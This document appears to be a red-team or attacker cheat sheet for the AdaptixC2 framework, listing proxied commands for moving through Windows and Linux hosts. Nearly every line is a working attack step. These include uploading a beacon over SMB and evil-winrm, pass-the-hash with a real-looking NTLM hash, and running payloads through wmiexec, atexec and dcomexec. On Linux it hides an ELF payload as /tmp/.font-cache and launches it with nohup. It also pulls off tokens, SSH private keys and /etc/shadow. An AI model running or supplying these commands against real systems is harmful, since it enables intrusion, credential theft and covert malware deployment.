# AdaptixC2 — remote via SOCK (no jump, no CME)

SOCK is up. Operator box: `proxychains -q`. No `jump`, no `crackmapexec` / `nxc`, no `psexec.py` / `smbexec.py` (SCM = jump-class). ≤4 threads. No `nmap -sS`.

---

## Windows

### Upload

```bash
proxychains -q smbclient //10.40.19.90/C$ -U 'CORP\elena.rossi%REDACTED' -c 'put svc_beacon.exe ProgramData\Update\svc.exe'
# SMB one-shot put

proxychains -q smbclient.py 'CORP/elena.rossi:REDACTED@10.40.19.90'
# then: use C$ → put svc_beacon.exe Windows/Temp/svc.exe

proxychains -q smbclient.py -hashes :fc525c9683e8fe067095ba2ddc1c1666 'CORP/elena.rossi@10.40.19.90'
# PtH SMB — put from there

proxychains -q evil-winrm -i 10.40.19.90 -u elena.rossi -p 'REDACTED' -d CORP
# in-shell: upload ./svc_beacon.exe C:\\ProgramData\\Update\\svc.exe
```

### Download

```bash
proxychains -q smbclient //10.40.19.90/C$ -U 'CORP\elena.rossi%REDACTED' -c 'get azp\.token loot_azp.token'
# SMB one-shot get

proxychains -q smbclient.py 'CORP/elena.rossi:REDACTED@10.40.19.90'
# use C$ → get azp/.token loot_azp.token

proxychains -q smbclient.py -hashes :fc525c9683e8fe067095ba2ddc1c1666 'CORP/elena.rossi@10.40.19.90'
# PtH get

proxychains -q evil-winrm -i 10.40.19.90 -u elena.rossi -p 'REDACTED' -d CORP
# in-shell: download C:\\azp\\.token ./loot_azp.token
```

### Execute — single command

```bash
proxychains -q wmiexec.py 'CORP/elena.rossi:REDACTED@10.40.19.90' whoami
# one cmd, WMI, stdout

proxychains -q wmiexec.py -hashes :fc525c9683e8fe067095ba2ddc1c1666 'CORP/elena.rossi@10.40.19.90' 'hostname & whoami'
# PtH + one cmd

proxychains -q wmiexec.py -silentcommand 'CORP/elena.rossi:REDACTED@10.40.19.90' 'C:\ProgramData\Update\svc.exe'
# fire-and-forget, no stdout (start payload)

proxychains -q atexec.py 'CORP/elena.rossi:REDACTED@10.40.19.90' 'whoami'
# one cmd via Task Scheduler (WMI blocked)

proxychains -q dcomexec.py 'CORP/elena.rossi:REDACTED@10.40.19.90' whoami
# one cmd via DCOM

proxychains -q python3 - <<'PY'
import winrm
s = winrm.Session('10.40.19.90', auth=('CORP\\elena.rossi', 'REDACTED'), transport='ntlm')
r = s.run_cmd('whoami')
print(r.std_out.decode(), r.std_err.decode())
PY
# one cmd via WinRM (no full evil-winrm session)
```

Stage: **upload** then `wmiexec.py -silentcommand`. Not jump.

---

## Linux

### Upload

```bash
proxychains -q scp -o IdentitiesOnly=yes -i ./id_ed25519 ./gopher.elf nest@10.20.40.55:/tmp/.font-cache
# key, one-shot put

proxychains -q ssh -o IdentitiesOnly=yes -i ./id_ed25519 nest@10.20.40.55 'cat > /tmp/.font-cache; chmod +x /tmp/.font-cache' < ./gopher.elf
# stdin put — one SSH, no scp

proxychains -q sftp -o IdentitiesOnly=yes -i ./id_ed25519 nest@10.20.40.55 <<'EOF'
put ./gopher.elf /tmp/.font-cache
chmod 755 /tmp/.font-cache
bye
EOF
# sftp batch

proxychains -q sshpass -p 'REDACTED' scp -o StrictHostKeyChecking=accept-new ./gopher.elf nest@10.20.40.55:/tmp/.font-cache
# password put
```

### Download

```bash
proxychains -q scp -o IdentitiesOnly=yes -i ./id_ed25519 nest@10.20.40.55:/home/nest/.ssh/id_ed25519 ./id_ed25519
# key, one-shot get

proxychains -q ssh -o IdentitiesOnly=yes -i ./id_ed25519 nest@10.20.40.55 'cat /home/nest/.ssh/id_ed25519' > ./id_ed25519
# stdout get — one SSH, no scp

proxychains -q sftp -o IdentitiesOnly=yes -i ./id_ed25519 nest@10.20.40.55 <<'EOF'
get /home/nest/.ssh/id_ed25519 ./id_ed25519
bye
EOF
# sftp batch

proxychains -q sshpass -p 'REDACTED' scp -o StrictHostKeyChecking=accept-new nest@10.20.40.55:/etc/shadow ./shadow
# password get
```

### Execute — single command

```bash
proxychains -q ssh -o BatchMode=yes -o IdentitiesOnly=yes -i ./id_ed25519 nest@10.20.40.55 'id; hostname'
# key, one cmd, stdout

proxychains -q ssh -o BatchMode=yes -o IdentitiesOnly=yes -i ./id_ed25519 nest@10.20.40.55 'nohup /tmp/.font-cache >/dev/null 2>&1 &'
# fire-and-forget payload

proxychains -q sshpass -p 'REDACTED' ssh -o StrictHostKeyChecking=accept-new nest@10.20.40.55 'id; hostname'
# password, one cmd
```

Stage: **upload** then `ssh 'nohup … &'`. Not jump.
